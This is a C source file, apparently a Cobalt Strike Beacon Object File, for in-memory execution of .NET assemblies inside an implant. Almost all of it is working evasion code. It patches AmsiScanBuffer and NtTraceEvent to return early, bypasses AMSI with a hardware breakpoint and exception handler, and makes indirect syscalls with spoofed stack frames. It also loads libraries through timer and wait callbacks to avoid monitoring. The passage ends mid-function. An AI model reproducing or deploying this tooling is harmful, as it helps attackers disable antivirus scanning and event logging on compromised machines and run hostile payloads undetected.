#include <windows.h>
#include "Native.h"
#include "Vulcan.h"
#include "VxTable.h"
#include "Macros.h"
#include "Draugr.h"
#include "Beacon.h"
#include "ClrStructs.h"
#include "Bofdefs.h"

typedef HRESULT(WINAPI* xCLRCreateInstance) (
    _In_    REFCLSID    clsid,
    _In_    REFIID*     riid,
    _Out_   LPVOID*     ppInterface
);

typedef enum _PROXY_METHOD {
    PROXY_NONE = 0,
    PROXY_DRAUGR = 1,
    PROXY_REGWAIT = 2,
    PROXY_TIMER = 3
} PROXY_METHOD;

typedef enum _AMSI_EVASION_METHOD {
    AMSI_NONE = 0,
    AMSI_PATCH = 1,
    AMSI_HWBP = 2
} AMSI_EVASION_METHOD;

typedef enum _ETW_EVASION_METHOD {
    ETW_NONE = 0,
    ETW_PATCH_NTDLL = 1
} ETW_EVASION_METHOD;

typedef struct _CONFIG {
    PROXY_METHOD        ProxyMethod;
    AMSI_EVASION_METHOD AmsiEvasion;
    ETW_EVASION_METHOD  EtwEvasion;
    WCHAR               PipeName[128];
    WCHAR               AppDomainName[64];
} CONFIG, *PCONFIG;

VX_TABLE				VxTable = { 0 };
SYNTHETIC_STACK_FRAME	SyntheticStackframe = { 0 };

const char v4[] = { 0x76,0x34,0x2E,0x30,0x2E,0x33,0x30,0x33,0x31,0x39 };
const char v2[] = { 0x76,0x32,0x2E,0x30,0x2E,0x35,0x30,0x37,0x32,0x37 };

const wchar_t wClrV2[] = L"v2.0.50727";
const wchar_t wClrV4[] = L"v4.0.30319";

BYTE				OgAmsiScanBuffer[0x10];
BYTE				OgNtTraceEvent[0x10];

WCHAR   wPipeNameBegin[] = L"\\\\.\\pipe\\";


#define C_DW64(x)					((DWORD64)x)
#define PIPENAME_BEGIN_SIZE			(sizeof(wPipeNameBegin))
#define     PIPE_SIZE       0x10000

/**
 * @brief Custom memory copy implementation
 * 
 * Copies Size bytes from source to destination buffer in reverse order.
 * 
 * @param Dst Pointer to destination buffer
 * @param Src Pointer to source buffer
 * @param Size Number of bytes to copy
 */
void _memcpy(
	_In_	PBYTE	Dst,
	_In_	PBYTE	Src,
	_In_	DWORD	Size
)
{
	while(Size--) {
		Dst[Size] = Src[Size];
	}
}

/**
 * @brief Custom memory set implementation
 * 
 * Sets Size bytes of Data buffer to the specified Value in reverse order.
 * 
 * @param Data Pointer to buffer to fill
 * @param Value Byte value to set
 * @param Size Number of bytes to set
 */
void _memset(
	_In_	PBYTE	Data,
	_In_	BYTE	Value,
	_In_	DWORD	Size 
)
{
	while(Size--)
	{
		Data[Size] = Value;
	}
}

/**
 * @brief Detects the CLR version from assembly content
 * 
 * Scans the assembly bytes to detect whether it targets CLR v2.0.50727 or v4.0.30319
 * by searching for version strings in the assembly metadata.
 * 
 * @param pAssemblyContent Pointer to the assembly bytes
 * @param dwAssemblySize Size of the assembly in bytes
 * @return 2 for CLR v2.0.50727, 4 for CLR v4.0.30319, or undefined if version not found
 */
DWORD	GetVersionOfClr(
	_In_	PBYTE	pAssemblyContent,
	_In_	DWORD	dwAssemblySize
)
{
	for (DWORD i = 0; i < (dwAssemblySize - sizeof(v2)); i++)
	{
		if (
			pAssemblyContent[i + 0] == v2[0] &&
			pAssemblyContent[i + 1] == v2[1] &&
			pAssemblyContent[i + 2] == v2[2] &&
			pAssemblyContent[i + 3] == v2[3] &&
			pAssemblyContent[i + 4] == v2[4] &&
			pAssemblyContent[i + 5] == v2[5] &&
			pAssemblyContent[i + 6] == v2[6] &&
			pAssemblyContent[i + 7] == v2[7] &&
			pAssemblyContent[i + 8] == v2[8] &&
			pAssemblyContent[i + 9] == v2[9]
			)
		{
			return 2;
		}
		else if (
			pAssemblyContent[i + 0] == v4[0] &&
			pAssemblyContent[i + 1] == v4[1] &&
			pAssemblyContent[i + 2] == v4[2] &&
			pAssemblyContent[i + 3] == v4[3] &&
			pAssemblyContent[i + 4] == v4[4] &&
			pAssemblyContent[i + 5] == v4[5] &&
			pAssemblyContent[i + 6] == v4[6] &&
			pAssemblyContent[i + 7] == v4[7] &&
			pAssemblyContent[i + 8] == v4[8] &&
			pAssemblyContent[i + 9] == v4[9]
			)
		{
			return 4;
		}
		else
		{
			continue;
		}
	}

    return 0;
}

/**
 * @brief Patches AMSI by modifying AmsiScanBuffer to return immediately
 * 
 * Changes the first 4 bytes of AmsiScanBuffer to "xor rax, rax; ret" (0x48 0x31 0xC0 0xC3)
 * to bypass AMSI scanning. Saves original bytes for restoration.
 * 
 * @param hAmsi Handle to the loaded amsi.dll module
 * @return TRUE if patching succeeded, FALSE otherwise
 */
BOOL AmsiPatch(
    _In_    HMODULE     hAmsi
)
{
    PVOID   pAmsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");
    if (!pAmsiScanBuffer) {
        BeaconPrintf(CALLBACK_ERROR, "Can't resolve AmsiScanBuffer !\n");
        return FALSE;
    }

	void* pProtectAddress = pAmsiScanBuffer;
	SIZE_T uProtectSize = 0x1000;
	ULONG_PTR uOldProtect = 0;
	NTSTATUS	Status = 0;

	Status = DRAUGR_SYSCALL(NtProtectVirtualMemory, NtCurrentProcess, &pProtectAddress, &uProtectSize, PAGE_READWRITE, &uOldProtect);
	if(NT_ERROR(Status)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't change memory protection of AMSI!AmsiScanBuffer ! STATUS : 0x%llx", Status);
		return FALSE;
	}

	_memcpy(OgAmsiScanBuffer, pAmsiScanBuffer, 4);

    ((PBYTE)pAmsiScanBuffer)[0] = 0x48;
    ((PBYTE)pAmsiScanBuffer)[1] = 0x31;
    ((PBYTE)pAmsiScanBuffer)[2] = 0xC0;
    ((PBYTE)pAmsiScanBuffer)[3] = 0xC3;

	pProtectAddress = pAmsiScanBuffer;
	uProtectSize = 0x1000;

	Status = DRAUGR_SYSCALL(NtProtectVirtualMemory, NtCurrentProcess, &pProtectAddress, &uProtectSize, uOldProtect, &uOldProtect);
	if(NT_ERROR(Status)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't restore memory protection of AMSI!AmsiScanBuffer !");
		return FALSE;
	}

    return TRUE;
}

/**
 * @brief Restores the original bytes of AmsiScanBuffer
 * 
 * Reverses the AMSI patch by restoring the original 4 bytes that were saved
 * during AmsiPatch execution.
 * 
 * @param hAmsi Handle to the loaded amsi.dll module
 * @return TRUE if restoration succeeded, FALSE otherwise
 */
BOOL	RestoreAmsi(
	_In_    HMODULE     hAmsi
)
{
    PVOID   pAmsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");
    if (!pAmsiScanBuffer) {
        BeaconPrintf(CALLBACK_ERROR, "Can't resolve AmsiScanBuffer !\n");
        return FALSE;
    }

	void* pProtectAddress = pAmsiScanBuffer;
	SIZE_T uProtectSize = 0x1000;
	ULONG_PTR uOldProtect = 0;
	NTSTATUS	Status = 0;

	Status = DRAUGR_SYSCALL(NtProtectVirtualMemory, NtCurrentProcess, &pProtectAddress, &uProtectSize, PAGE_READWRITE, &uOldProtect);
	if(NT_ERROR(Status)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't change memory protection of AMSI!AmsiScanBuffer ! STATUS : 0x%llx", Status);
		return FALSE;
	}

	_memcpy(pAmsiScanBuffer, OgAmsiScanBuffer, 4);

	pProtectAddress = pAmsiScanBuffer;
	uProtectSize = 0x1000;

	Status = DRAUGR_SYSCALL(NtProtectVirtualMemory, NtCurrentProcess, &pProtectAddress, &uProtectSize, uOldProtect, &uOldProtect);
	if(NT_ERROR(Status)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't restore memory protection of AMSI!AmsiScanBuffer !");
		return FALSE;
	}

    return TRUE;
}

/**
 * @brief Patches ETW by modifying NtTraceEvent to return immediately
 * 
 * Changes the first 4 bytes of NtTraceEvent to "xor rax, rax; ret" (0x48 0x31 0xC0 0xC3)
 * to disable ETW event tracing. Saves original bytes for restoration.
 * 
 * @return TRUE if patching succeeded, FALSE otherwise
 */
BOOL PatchEtw()
{
    HMODULE hNtdll = GetModuleHandleA("Ntdll.dll");
    if (!hNtdll) {
        return FALSE;
    }

    PVOID pNtTraceEvent = GetProcAddress(hNtdll, "NtTraceEvent");
    if (!pNtTraceEvent) {
	    BeaconPrintf(CALLBACK_ERROR, "Can't resolve NtTraceEvent !\n");
        return FALSE;
    }

	void* pProtectAddress = pNtTraceEvent;
	SIZE_T uProtectSize = 0x1000;
	ULONG_PTR uOldProtect = 0;
	NTSTATUS	Status = 0;

	Status = DRAUGR_SYSCALL(NtProtectVirtualMemory, NtCurrentProcess, &pProtectAddress, &uProtectSize, PAGE_READWRITE, &uOldProtect);
	if(NT_ERROR(Status)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't change memory protection of NTDLL!NtNtraceEvent !");
		return FALSE;
	}

	_memcpy(OgNtTraceEvent, pNtTraceEvent, 4);

    ((PBYTE)pNtTraceEvent)[0] = 0x48;
    ((PBYTE)pNtTraceEvent)[1] = 0x31;
    ((PBYTE)pNtTraceEvent)[2] = 0xC0;
    ((PBYTE)pNtTraceEvent)[3] = 0xC3;

	pProtectAddress = pNtTraceEvent;
	uProtectSize = 0x1000;

	Status = DRAUGR_SYSCALL(NtProtectVirtualMemory, NtCurrentProcess, &pProtectAddress, &uProtectSize, uOldProtect, &uOldProtect);
	if(NT_ERROR(Status)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't restore memory protection of NTDLL!NtNtraceEvent !");
		return FALSE;
	}

    return TRUE;
}

/**
 * @brief Restores the original bytes of NtTraceEvent
 * 
 * Reverses the ETW patch by restoring the original 4 bytes that were saved
 * during PatchEtw execution.
 * 
 * @return TRUE if restoration succeeded, FALSE otherwise
 */
BOOL RestoreEtw()
{
 	HMODULE hNtdll = GetModuleHandleA("Ntdll.dll");
    if (!hNtdll) {
        return FALSE;
    }

    PVOID pNtTraceEvent = GetProcAddress(hNtdll, "NtTraceEvent");
    if (!pNtTraceEvent) {
	    BeaconPrintf(CALLBACK_ERROR, "Can't resolve NtTraceEvent !\n");
        return FALSE;
    }

	void* pProtectAddress = pNtTraceEvent;
	SIZE_T uProtectSize = 0x1000;
	ULONG_PTR uOldProtect = 0;
	NTSTATUS	Status = 0;

	Status = DRAUGR_SYSCALL(NtProtectVirtualMemory, NtCurrentProcess, &pProtectAddress, &uProtectSize, PAGE_READWRITE, &uOldProtect);
	if(NT_ERROR(Status)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't change memory protection of NTDLL!NtNtraceEvent !");
		return FALSE;
	}

	_memcpy(pNtTraceEvent, OgNtTraceEvent, 4);

	pProtectAddress = pNtTraceEvent;
	uProtectSize = 0x1000;

	Status = DRAUGR_SYSCALL(NtProtectVirtualMemory, NtCurrentProcess, &pProtectAddress, &uProtectSize, uOldProtect, &uOldProtect);
	if(NT_ERROR(Status)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't restore memory protection of NTDLL!NtNtraceEvent !");
		return FALSE;
	}

    return TRUE;
}

/**
 * @brief Finds the next RET instruction (0xC3) in memory
 * 
 * Scans forward from the given address until a RET instruction is found.
 * Used by the exception handler to redirect execution flow.
 * 
 * @param StartParsing Pointer to start scanning from
 * @return Pointer to the RET instruction
 */
PVOID   FindRetInstruction(
    _In_    PBYTE   StartParsing
)
{
    while (TRUE) {
        if (*StartParsing == 0xC3)
            return StartParsing;
        else
            StartParsing++;
    }
}

/**
 * @brief Vectored Exception Handler for AMSI HWBP-based bypass
 * 
 * Handles single-step exceptions triggered by hardware breakpoints on AmsiScanBuffer.
 * When AmsiScanBuffer is called, redirects execution to a RET instruction and sets
 * RAX to 0, effectively bypassing the scan.
 * 
 * @param ExceptionInfo Pointer to exception information structure
 * @return EXCEPTION_CONTINUE_EXECUTION to continue execution, EXCEPTION_CONTINUE_SEARCH otherwise
 */
LONG    ExceptionHandler(
    _In_    PEXCEPTION_POINTERS ExceptionInfo
)
{

	if (ExceptionInfo->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP) {
		return EXCEPTION_CONTINUE_SEARCH;
	}

    do
    {
        HMODULE hAmsi = GetModuleHandleA("amsi.dll");
        if (!hAmsi) {
			BeaconPrintf(CALLBACK_ERROR, "VEH Handler can't find address of AMSI module !");
            break;
        }

        PVOID pAmsiScanBuffer   = GetProcAddress(hAmsi, "AmsiScanBuffer");
        if (!pAmsiScanBuffer) {
			BeaconPrintf(CALLBACK_ERROR, "VEH Handler can't find address of AMSI!AmsiScanBuffer !");
            break;
        }

        if (ExceptionInfo->ExceptionRecord->ExceptionAddress == pAmsiScanBuffer) {
            BeaconPrintf(CALLBACK_CUSTOM, "AmsiScanBuffer is under our control !");
            ExceptionInfo->ContextRecord->Rip = FindRetInstruction(pAmsiScanBuffer);
            ExceptionInfo->ContextRecord->Rax = 0;
            ExceptionInfo->ContextRecord->EFlags |= (1 << 16);
            break;
        }

    } while (FALSE);
    return EXCEPTION_CONTINUE_EXECUTION;
  
}

/**
 * @brief Sets a hardware breakpoint on AmsiScanBuffer
 * 
 * Configures DR0 debug register to trigger on execution of AmsiScanBuffer.
 * Uses NtContinue to apply the modified context with hardware breakpoint enabled.
 * 
 * @param pAmsiScanBuffer Pointer to AmsiScanBuffer function to breakpoint
 * @return NTSTATUS code from NtContinue
 */
NTSTATUS    PutHwbp(
    _In_    PVOID   pAmsiScanBuffer
)
{
    CONTEXT Ctx = { 0 };
    Ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    RtlCaptureContext(&Ctx);
    Ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    Ctx.Dr0 = pAmsiScanBuffer;
    Ctx.Dr7 |= (1 << 0);  		
    Ctx.Dr7 &= ~(1 << 16);		
    Ctx.Dr7 &= ~(1 << 17);

    return DRAUGR_SYSCALL(NtContinue, &Ctx, FALSE);
}

/**
 * @brief Removes hardware breakpoint by clearing debug registers
 * 
 * Clears the debug registers to remove the hardware breakpoint set by PutHwbp.
 * 
 * @return NTSTATUS code from NtContinue
 */
NTSTATUS    RemoveHwbp()
{
    CONTEXT Ctx = { 0 };
    Ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    return DRAUGR_SYSCALL(NtContinue, &Ctx, FALSE);
}

/**
 * @brief Convert milliseconds to LARGE_INTEGER for NtWaitForSingleObject
 * 
 * NtWaitForSingleObject uses 100-nanosecond intervals.
 * Negative values = relative timeout
 * Positive values = absolute time
 * 
 * @param dwMilliseconds Timeout in milliseconds (0 = no wait, INFINITE = -1)
 * @param pTimeout Output LARGE_INTEGER (in 100ns units)
 */
VOID MsToLargeInteger(
    _In_    DWORD           dwMilliseconds,
    _Out_   PLARGE_INTEGER  pTimeout
)
{
    _memset(pTimeout, 0, sizeof(LARGE_INTEGER));
    pTimeout->QuadPart = -( ((LONGLONG)dwMilliseconds) * 10000);
}

/**
 * @brief Loads a DLL module using various proxy execution methods for evasion
 * 
 * This function provides multiple techniques to load a library while avoiding
 * direct LoadLibraryA calls that might be monitored. It supports direct loading,
 * DRAUGR obfuscation, timer queue callbacks, and registered wait object callbacks.
 * 
 * @param lpModuleName Name of the module to load (e.g., "user32.dll")
 * @param Proxy The proxy method to use for loading (PROXY_NONE, PROXY_DRAUGR, 
 *              PROXY_TIMER, or PROXY_REGWAIT)
 * @param pHmodule Pointer to receive the loaded module handle
 * 
 * @return TRUE if the module was successfully loaded, FALSE otherwise
 * 
 * @note PROXY_TIMER and PROXY_REGWAIT methods execute LoadLibraryA asynchronously
 *       via callback mechanisms, providing additional evasion capabilities
 */
BOOL ProxyLoadLibraryA(
    _In_    LPSTR           lpModuleName,
    _In_    PROXY_METHOD    Proxy,
    _Inout_ HMODULE*        pHmodule
)
{
	*pHmodule = GetModuleHandleA(lpModuleName);
	if(*pHmodule) {
		return TRUE;
	}

    HMODULE pKernel32 = GetModuleHandleA("Kernel32.dll");
    if (!pKernel32) {
        return FALSE;
    }

    PVOID pLoadLibraryA = GetProcAddress(pKernel32, "LoadLibraryA");
    PVOID pGetModuleHandleA = GetProcAddress(pKernel32, "GetModuleHandleA");
    
    if (!pLoadLibraryA || !pGetModuleHandleA) {
        return FALSE;
    }

    switch (Proxy)
    {

		case PROXY_NONE:
		{
			*pHmodule = LoadLibraryA(lpModuleName);
            if (!*pHmodule) {
                return FALSE;  
            }
            return TRUE;
		}

        case PROXY_DRAUGR:
        {
            *pHmodule = DRAUGR_API(pLoadLibraryA, lpModuleName);
            if (!*pHmodule) {
                return FALSE;  
            }
            return TRUE;
        }

        case PROXY_TIMER:
        {
            PVOID pCreateTimerQueue         = GetProcAddress(pKernel32, "CreateTimerQueue");
            PVOID pCreateTimerQueueTimer    = GetProcAddress(pKernel32, "CreateTimerQueueTimer");
            PVOID pDeleteTimerQueueEx       = GetProcAddress(pKernel32, "DeleteTimerQueueEx");

            if (!pCreateTimerQueue || !pCreateTimerQueueTimer || !pDeleteTimerQueueEx)
            {
                return FALSE;
            }

            HANDLE hTimerQueue = DRAUGR_API(pCreateTimerQueue, NULL);
            if (!hTimerQueue)
            {
                return FALSE;
            }

            HANDLE hNewTimer = NULL;

            if (!DRAUGR_API(pCreateTimerQueueTimer,
                            &hNewTimer,
                            hTimerQueue,
                            pLoadLibraryA,
                            lpModuleName,
                            100, 
                            0,   
                            WT_EXECUTEINTIMERTHREAD))
            {
                DRAUGR_API(pDeleteTimerQueueEx, hTimerQueue, NULL);
                return FALSE;
            }

            HANDLE hCompletionEvent = NULL;
            OBJECT_ATTRIBUTES objAttr;
            InitializeObjectAttributes(&objAttr, NULL, 0, NULL, NULL);

            NTSTATUS Status = DRAUGR_SYSCALL(NtCreateEvent,
                                             &hCompletionEvent,
                                             EVENT_ALL_ACCESS,
                                             &objAttr,
                                             NotificationEvent,
                                             FALSE);

            if (!NT_SUCCESS(Status))
            {
                DRAUGR_API(pDeleteTimerQueueEx, hTimerQueue, NULL);
                return FALSE;
            }

            LARGE_INTEGER delay;
            MsToLargeInteger(500, &delay);
            DRAUGR_SYSCALL(NtWaitForSingleObject, hCompletionEvent, FALSE, &delay);

            DRAUGR_API(pDeleteTimerQueueEx, hTimerQueue, hCompletionEvent);

            if(hCompletionEvent) {
                DRAUGR_SYSCALL(NtClose, hCompletionEvent);
            }
            *pHmodule = GetModuleHandleA(lpModuleName);
            if (!*pHmodule)
            {
                return FALSE;
            }

            return TRUE;
        }

		case PROXY_REGWAIT:
        {
            PVOID pRegisterWaitForSingleObject  = GetProcAddress(pKernel32, "RegisterWaitForSingleObject");
            PVOID pUnregisterWait               = GetProcAddress(pKernel32, "UnregisterWait");
            
            if (!pRegisterWaitForSingleObject || !pUnregisterWait) {
                BeaconPrintf(CALLBACK_ERROR, "[!] Can't resolve RegisterWaitForSingleObject");
                return FALSE;
            }

            HANDLE hEvent = NULL;
            OBJECT_ATTRIBUTES objAttr;
            InitializeObjectAttributes(&objAttr, NULL, 0, NULL, NULL);
            
            NTSTATUS Status = DRAUGR_SYSCALL(NtCreateEvent, &hEvent, EVENT_ALL_ACCESS, &objAttr, NotificationEvent, FALSE);
            if (NT_ERROR(Status)) {
                BeaconPrintf(CALLBACK_ERROR, "[!] NtCreateEvent failed: 0x%llx", Status);

                return FALSE;
            }

            HANDLE hNewWaitObject = NULL;
            if (!DRAUGR_API(pRegisterWaitForSingleObject, &hNewWaitObject, hEvent, pLoadLibraryA, lpModuleName, INFINITE, WT_EXECUTEONLYONCE))
            {
                BeaconPrintf(CALLBACK_ERROR, "[!] RegisterWaitForSingleObject failed: %d", GetLastError());
                DRAUGR_SYSCALL(NtClose, hEvent);
                return FALSE;
            }

            DRAUGR_SYSCALL(NtSetEvent, hEvent, NULL);

            LARGE_INTEGER delay;
            MsToLargeInteger(500, &delay);
            DRAUGR_SYSCALL(NtWaitForSingleObject, hEvent, NULL, &delay);

            DRAUGR_API(pUnregisterWait, hNewWaitObject);
            DRAUGR_SYSCALL(NtClose, hEvent);

            *pHmodule = GetModuleHandleA(lpModuleName);
            if (!*pHmodule) {
                BeaconPrintf(CALLBACK_ERROR, "[!] Module %s not loaded after wait", lpModuleName);
                return FALSE;
            }
            return TRUE;
		}

        default:
            return FALSE;
    }
}

/**
 * @brief Loads required DLLs using the specified proxy method
 * 
 * Loads amsi.dll, OleAut32.dll, mscoree.dll, and User32.dll using the chosen
 * proxy loading technique for evasion purposes.
 * 
 * @param Proxy The proxy method to use for loading libraries
 * @param pAmsi Output pointer for amsi.dll handle
 * @param pOle32 Output pointer for OleAut32.dll handle
 * @param pMsCoree Output pointer for mscoree.dll handle
 * @param pUser32 Output pointer for User32.dll handle
 * @return TRUE if all libraries loaded successfully, FALSE otherwise
 */
BOOL	LoadNeededLibrary(
	_In_	PROXY_METHOD	Proxy,
	_Inout_ PVOID*			pAmsi,
	_Inout_ PVOID*			pOle32,
	_Inout_ PVOID*			pMsCoree,
	_Inout_ PVOID*			pUser32
)
{
	if(!ProxyLoadLibraryA("amsi.dll", Proxy, pAmsi)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't load Amsi.dll !");
		return FALSE;
	}

	if(!ProxyLoadLibraryA("OleAut32.dll", Proxy, pOle32)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't load OleAut32.dll !");
		return FALSE;
	}

	if(!ProxyLoadLibraryA("mscoree.dll", Proxy, pMsCoree)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't load mscoree.dll !");
		return FALSE;
	}

	if(!ProxyLoadLibraryA("User32.dll", Proxy, pUser32)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't load User32.dll !");
		return FALSE;
	}


	return TRUE;
}

/**
 * @brief Loads and executes a .NET assembly in a custom AppDomain using the CLR hosting API
 *
 * This function creates a custom AppDomain, loads a .NET assembly from memory into it,
 * executes the assembly's entry point with optional arguments, and properly unloads
 * the AppDomain to clean up resources.
 *
 * @param pAssemblyContent Pointer to the assembly bytes in memory
 * @param dwAssemblySize Size of the assembly in bytes
 * @param lpwAssemblyArgs Optional wide string containing space-separated arguments for the assembly (can be NULL)
 * @param lpwAppDomainName Optional wide string for the custom AppDomain name (uses "CustomDomain" if NULL)
 *
 * @return HRESULT indicating success (S_OK) or failure code
 *
 * @note The assembly is automatically unloaded when the custom AppDomain is destroyed
 * @note Supports both CLR v2.0.50727 and v4.0.30319
 * @note The function automatically detects the CLR version from the assembly metadata
 */
HRESULT ExecuteAssembly(
    _In_    PVOID   pAssemblyContent,
    _In_    DWORD   dwAssemblySize,
    _In_    LPWSTR  lpwAssemblyArgs,
    _In_    LPWSTR  lpwAppDomainName,
	_In_	HMODULE	pOle32,
	_In_	HMODULE	pMscoree,
	_In_	HMODULE	pAmsi
)
{
	HMODULE				pKernel32 = GetModuleHandleA("Kernel32.dll");

	if(!pOle32 || !pMscoree || !pKernel32) {
		BeaconPrintf(CALLBACK_ERROR, "Can't resolve module in ExecuteAssemblyy function !");
		return E_ABORT;
	}

	PVOID pSysAllocString 			= GetProcAddress(pOle32, "SysAllocString");
	PVOID pSysFreeString 			= GetProcAddress(pOle32, "SysFreeString");
	PVOID pSafeArrayCreate 			= GetProcAddress(pOle32, "SafeArrayCreate");
	PVOID pSafeArrayAccessData 		= GetProcAddress(pOle32, "SafeArrayAccessData");
	PVOID pSafeArrayUnaccessData 	= GetProcAddress(pOle32, "SafeArrayUnaccessData");
	PVOID pSafeArrayPutElement 		= GetProcAddress(pOle32, "SafeArrayPutElement");
	PVOID pSafeArrayDestroy 		= GetProcAddress(pOle32, "SafeArrayDestroy");
	PVOID pVariantInit 				= GetProcAddress(pOle32, "VariantInit");
	PVOID pVariantClear 			= GetProcAddress(pOle32, "VariantClear");
	
	if(
		!pSysAllocString 		||
		!pSysFreeString 		||
		!pSafeArrayCreate 		||
		!pSafeArrayAccessData 	||
		!pSafeArrayUnaccessData	||
		!pSafeArrayPutElement 	||
		!pSafeArrayDestroy 		||
		!pVariantInit 			||
		!pVariantClear) 
		{
			BeaconPrintf(CALLBACK_ERROR, "Can't resolve function in ole32 !");
			return E_ABORT;
		}


    xCLRCreateInstance CLRCreateInstance = (xCLRCreateInstance)GetProcAddress(pMscoree, "CLRCreateInstance");
    if (!CLRCreateInstance) {
		BeaconPrintf(CALLBACK_ERROR, "Can't resolve CLRCreateInstance");
        return E_ABORT;
    }

    PVOID pFreeLibrary = GetProcAddress(pKernel32, "FreeLibrary");
    if (!pFreeLibrary) {
      BeaconPrintf(CALLBACK_ERROR, "Can't resolve FreeLibrary");
      return E_ABORT;
    }

    ICLRMetaHost *pMetaHost = NULL;
    IEnumUnknown *pRuntimeEnum = NULL;
    ICLRRuntimeInfo *pRuntimeInfo = NULL;
    ICorRuntimeHost *pRuntimeHost = NULL;
    IUnknown *pAppDomainThunk = NULL;
    IAppDomain *pAppDomain = NULL;
    IAppDomain *pCustomAppDomain = NULL;
    IUnknown *pCustomAppDomainThunk = NULL;
    IAssembly *pAssembly = NULL;
    IMethodInfo *pMethodInfo = NULL;

    HRESULT             hRes = S_OK;

    DWORD dwVersionOfClr = GetVersionOfClr(pAssemblyContent, dwAssemblySize);
    if(dwVersionOfClr == 0) {
        BeaconPrintf(CALLBACK_ERROR, "Can't find the CLR version of assembly !");
        return E_ABORT;
    }
    /*
    if (dwVersionOfClr == 2) {
        BeaconPrintf(CALLBACK_OUTPUT, "CLR Version : %ws\n", wClrV2);
    }
    else {
        BeaconPrintf(CALLBACK_OUTPUT, "CLR Version : %ws\n", wClrV4);
    }
    */

    hRes = CLRCreateInstance(&xCLSID_CLRMetaHost, &xIID_ICLRMetaHost, (LPVOID*)&pMetaHost);
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "CLRCreateInstance fail ! Error : %llx\n", hRes);
        return hRes;
    }

    hRes = pMetaHost->lpVtbl->EnumerateLoadedRuntimes(pMetaHost, (HANDLE)-1, &pRuntimeEnum);
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "EnumerateLoadedRuntimes fail ! Error : %llx\n", hRes);
        return hRes;
    }

    if (dwVersionOfClr == 2) {
        hRes = pMetaHost->lpVtbl->GetRuntime(pMetaHost, wClrV2, &xIID_ICLRRuntimeInfo, (LPVOID*)&pRuntimeInfo);
    }
    else {
        hRes = pMetaHost->lpVtbl->GetRuntime(pMetaHost, wClrV4, &xIID_ICLRRuntimeInfo, (LPVOID*)&pRuntimeInfo);
    }
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "getRuntime fail ! Error : %llx\n", hRes);
        return hRes;
    }

    hRes = pRuntimeInfo->lpVtbl->GetInterface(pRuntimeInfo, &xCLSID_CorRuntimeHost, &xIID_ICorRuntimeHost, (LPVOID*)&pRuntimeHost);
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "GetInterface fail ! Error : %llx\n", hRes);
        return hRes;
    }

    hRes = pRuntimeHost->lpVtbl->Start(pRuntimeHost);
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "Start fail ! Error : %llx\n", hRes);
        return hRes;
    }

    hRes = pRuntimeHost->lpVtbl->GetDefaultDomain(pRuntimeHost, &pAppDomainThunk);
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "GetDefaultDomain fail ! Error : %llx\n", hRes);
        return hRes;
    }

    hRes = pAppDomainThunk->lpVtbl->QueryInterface(pAppDomainThunk, &xIID_AppDomain, (LPVOID*)&pAppDomain);
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "QueryInterface fail ! Error : %llx\n", hRes);
        return hRes;
    }

    LPWSTR lpwDomainName = (lpwAppDomainName != NULL && wcslen(lpwAppDomainName) > 0) ? lpwAppDomainName: L"CustomDomain";

    BSTR bstrDomainName = DRAUGR_API(pSysAllocString, lpwDomainName);
    hRes = pRuntimeHost->lpVtbl->CreateDomain(pRuntimeHost, bstrDomainName, NULL, &pCustomAppDomainThunk);
    DRAUGR_API(pSysFreeString, bstrDomainName);

    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "CreateDomain fail ! Error : %llx\n", hRes);
        return hRes;
    }

    hRes = pCustomAppDomainThunk->lpVtbl->QueryInterface(pCustomAppDomainThunk, &xIID_AppDomain, (LPVOID*)&pCustomAppDomain);
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "QueryInterface on custom domain fail ! Error : %llx\n", hRes);
        return hRes;
    }

    //BeaconPrintf(CALLBACK_OUTPUT, "Custom AppDomain created: %ws\n", lpwDomainName);

    SAFEARRAYBOUND rgsabound[1];
    rgsabound[0].cElements = dwAssemblySize;
    rgsabound[0].lLbound = 0;

    SAFEARRAY* pSafeArray = DRAUGR_API(pSafeArrayCreate, VT_UI1, 1, rgsabound);
    if (!pSafeArray) {
        BeaconPrintf(CALLBACK_ERROR, "Can't create safe array !\n");
        return E_OUTOFMEMORY;
    }

    PVOID pvData = NULL;
    hRes = DRAUGR_API(pSafeArrayAccessData, pSafeArray, &pvData);
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "Can't access to safe array !\n");
        return hRes;
    }

    _memcpy(pvData, pAssemblyContent, dwAssemblySize);
    hRes = DRAUGR_API(pSafeArrayUnaccessData, pSafeArray);
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "Can't unaccess to safe array !\n");
        return hRes;
    }

    hRes = pCustomAppDomain->lpVtbl->Load_3(pCustomAppDomain, pSafeArray, &pAssembly);
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "Load_3 fail ! Error : %llx\n", hRes);
        return hRes;
    }

    hRes = pAssembly->lpVtbl->EntryPoint(pAssembly, &pMethodInfo);
    if (FAILED(hRes)) {
        BeaconPrintf(CALLBACK_ERROR, "EntryPoint fail ! Error : %llx\n", hRes);
        return hRes;
    }

    VARIANT vtEmpty;
